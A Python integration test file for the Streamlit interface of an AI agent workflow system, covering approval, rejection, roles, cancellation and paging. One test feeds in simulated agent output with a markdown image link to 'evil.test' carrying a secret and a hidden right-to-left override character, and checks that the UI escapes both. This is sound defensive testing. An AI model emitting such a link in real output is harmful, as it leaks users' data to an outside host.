"""The Streamlit app, run headless against the real API, Postgres, and Redis."""

from __future__ import annotations

import subprocess
import sys
import threading
import time
from collections.abc import Callable, Iterator
from pathlib import Path
from uuid import UUID

import httpx
import pytest
from sqlalchemy import func, select, update
from streamlit.testing.v1 import AppTest

from maw.api.keys import create_key
from maw.api.services import Services, create_services
from maw.db.models import ApiKey, Approval, WorkflowRun
from maw.runtime.runner import Runner
from maw.schemas.enums import ApiKeyRole, RiskLevel
from maw.settings import Settings, get_settings
from maw.ui.client import ApiClient, ApiError
from tests.fakes import FakeTool, calls_tool, says
from tests.integration.conftest import World
from tests.integration.rules import lines, rule_agents
from tests.integration.test_api import RecordingQueue, emit, serve
from tests.integration.test_runner import agents
from tests.unit.graph.harness import NO_MEMORIES, plans, reviews

ROOT = Path(__file__).parents[2]
APP = ROOT / "src/maw/ui/app.py"


@pytest.fixture(scope="module")
def api(settings: Settings) -> Iterator[str]:
    def services(settings: Settings) -> Services:
        return Services(**{**vars(create_services(settings)), "queue": RecordingQueue()})

    with serve(settings, services) as url:
        yield url


@pytest.fixture
def log_in(world: World, api: str, monkeypatch: pytest.MonkeyPatch) -> Iterator[Callable[..., AppTest]]:
    monkeypatch.setenv("MAW_API_URL", api)
    get_settings.cache_clear()

    def log_in(role: str = "approver", run_id: UUID | None = None) -> AppTest:
        key = create_key(world.engine, workspace="main", role=ApiKeyRole(role), label="ui")
        app = AppTest.from_file(str(APP), default_timeout=20)
        if run_id is not None:
            app.query_params["run"] = str(run_id)
        app.run()
        app.text_input(key="api_key").set_value(key).run()
        return ok(app)

    yield log_in
    get_settings.cache_clear()


def ok(app: AppTest) -> AppTest:
    assert not app.exception, app.exception
    return app


def click(app: AppTest, label: str) -> AppTest:
    (button,) = [b for b in app.button if b.label == label]
    return ok(button.click().run())


def shown(app: AppTest) -> str:
    groups = (
        app.header,
        app.subheader,
        app.text,
        app.markdown,
        app.caption,
        app.code,
        app.error,
        app.warning,
    )
    return "\n".join(str(element.value) for group in groups for element in group)


def submit(app: AppTest, goal: str) -> UUID:
    app.text_area[0].set_value(goal)
    click(app, "Start")
    value = app.query_params["run"]
    return UUID(value if isinstance(value, str) else value[0])


def test_submit_approve_and_read_the_result(
    world: World, log_in: Callable[..., AppTest], tmp_path: Path
) -> None:
    runner: Runner = world.runtime(rule_agents(tmp_path)).runner
    app = log_in()
    run_id = submit(app, "risky")
    assert "⏳ queued" in shown(app)

    runner.start(run_id)
    app.run()
    page = shown(ok(app))
    assert "✋ awaiting approval" in page
    assert "Allow the agent to run send?" in page
    assert '"query": "hello"' in page
    click(app, "Run it")
    assert "Allow the agent" not in shown(app)

    (approval,) = world.rows(Approval, run_id)
    assert approval.status == "approved"
    runner.resume(run_id, approval.id)
    app.run()
    page = shown(ok(app))
    assert "✅ succeeded" in page
    assert "Done" in [m.value for m in app.markdown]
    for step in ("📋 Plan: Approach", "🔧 send started (risky)", "🔍 Review of find", "✋ Approval approved"):
        assert step in page
    assert not [b for b in app.button if b.label == "Cancel run"]
    assert len(lines(tmp_path, "sent")) == 1

    click(app, "← All runs")
    assert "risky" in shown(app)
    click(app, "Open")
    assert "✅ succeeded" in shown(app)


def test_rejecting_with_feedback_from_the_inbox(
    world: World, log_in: Callable[..., AppTest], tmp_path: Path
) -> None:
    app = log_in()
    run_id = submit(app, "risky")
    world.runtime(rule_agents(tmp_path)).runner.start(run_id)
    ok(app.radio(key="view").set_value("Approvals").run())
    assert "Allow the agent to run send?" in shown(app)
    app.text_area[0].set_value("Wrong person")
    click(app, "Do not run it")
    assert "Nothing is waiting." in shown(app)
    (approval,) = world.rows(Approval, run_id)
    assert (approval.status, approval.feedback) == ("rejected", "Wrong person")


def test_a_decision_that_comes_too_late_is_explained(
    world: World, log_in: Callable[..., AppTest], tmp_path: Path
) -> None:
    first = log_in()
    run_id = submit(first, "risky")
    world.runtime(rule_agents(tmp_path)).runner.start(run_id)
    first.run()
    second = log_in(run_id=run_id)
    click(first, "Do not run it")
    click(second, "Run it")
    assert "not recorded: this approval was already decided" in shown(second)
    (approval,) = world.rows(Approval, run_id)
    assert approval.status == "rejected"


def test_a_submitter_is_told_that_it_cannot_decide(
    world: World, log_in: Callable[..., AppTest], tmp_path: Path
) -> None:
    app = log_in("submitter")
    run_id = submit(app, "risky")
    world.runtime(rule_agents(tmp_path)).runner.start(run_id)
    app.run()
    click(app, "Run it")
    assert "approver role" in shown(app)
    assert world.pending(run_id)


def test_cancelling(world: World, log_in: Callable[..., AppTest]) -> None:
    app = log_in()
    run_id = submit(app, "Something")
    click(app, "Cancel run")
    assert "🚫 cancelled" in shown(app)
    assert world.run(run_id).status == "cancelled"


def test_untrusted_output_cannot_load_images_or_hide_arguments(
    world: World, log_in: Callable[..., AppTest]
) -> None:
    app = log_in()
    run_id = submit(app, "Try it")
    send = calls_tool("send", {"query": "a\u202eb"})
    tool = FakeTool("send", risk=RiskLevel.RISKY)
    world.runtime(agents(planner=[plans()], worker=[send], tools=[tool])).runner.start(run_id)
    app.run()
    assert "\\u202e" in app.code[0].value
    click(app, "Run it")
    answer = says("![x](https://evil.test/?d=secret)")
    second = agents(worker=[answer, NO_MEMORIES], reviewer=[reviews()], tools=[tool])
    (approval,) = world.rows(Approval, run_id)
    world.runtime(second).runner.resume(run_id, approval.id)
    app.run()
    assert "!\\[x](https://evil.test/?d=secret)" in [m.value for m in app.markdown]


def test_a_failed_submission_can_be_repeated_without_a_second_run(
    world: World, log_in: Callable[..., AppTest], monkeypatch: pytest.MonkeyPatch
) -> None:
    """The API stored the run, but its answer was lost."""
    app = log_in()
    original = ApiClient.submit

    def lose_answer(self: ApiClient, goal: str, idempotency_key: str) -> None:
        original(self, goal, idempotency_key)
        raise ApiError("cannot reach the API")

    monkeypatch.setattr(ApiClient, "submit", lose_answer)
    app.text_area[0].set_value("Once")
    click(app, "Start")
    assert "cannot reach the API" in shown(app)
    monkeypatch.setattr(ApiClient, "submit", original)
    click(app, "Start")
    with world.engine.connect() as conn:
        assert conn.scalar(select(func.count()).select_from(WorkflowRun)) == 1


def test_paging_through_runs(world: World, log_in: Callable[..., AppTest], api: str) -> None:
    key = create_key(world.engine, workspace="main", role=ApiKeyRole.SUBMITTER, label="x")
    for n in range(21):
        ApiClient(api, key).submit(f"goal number {n}", str(n))
    app = log_in()
    assert "goal number 20" in shown(app)
    assert "goal number 0" not in shown(app).splitlines()
    click(app, "Older")
    assert "goal number 0" in shown(app).splitlines()
    click(app, "Newest")
    assert "goal number 20" in shown(app)


def test_a_revoked_key(world: World, log_in: Callable[..., AppTest]) -> None:
    app = log_in()
    with world.engine.begin() as conn:
        conn.execute(update(ApiKey).values(revoked_at=func.now()))
    ok(app.run())
    assert "missing or invalid API key" in shown(app)


def test_the_client_follows_live_events_and_returns_when_it_is_quiet(
    world: World, api: str, tmp_path: Path
) -> None:
    key = create_key(world.engine, workspace="main", role=ApiKeyRole.SUBMITTER, label="x")
    client = ApiClient(api, key)
    run_id = client.submit("x", "k").id
    events = world.runtime(rule_agents(tmp_path)).events
    writer = threading.Timer(0.4, emit, args=(events, run_id, 2))
    writer.start()
    started = time.monotonic()
    assert [e.seq for e in client.events(run_id, after=0)] == [1, 2, 3]
    assert time.monotonic() - started < 4
    writer.join()
    emit(events, run_id, final=True)
    assert [e.seq for e in client.events(run_id, after=3)] == [4, 5]
    with pytest.raises(ApiError, match="not found"):
        list(client.events(UUID(int=0), after=0))


def test_the_real_server_starts() -> None:
    port = "18601"
    command = [sys.executable, "-m", "streamlit", "run", str(APP), "--server.port", port]
    process = subprocess.Popen(command, cwd=ROOT, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    try:
        deadline = time.monotonic() + 20
        while True:
            try:
                assert httpx.get(f"http://127.0.0.1:{port}/_stcore/health").text == "ok"
                break
            except httpx.ConnectError:
                assert time.monotonic() < deadline, "the server did not start"
                time.sleep(0.1)
    finally:
        process.terminate()
        output, _ = process.communicate(timeout=10)
    assert "127.0.0.1" in output  # not reachable from other machines
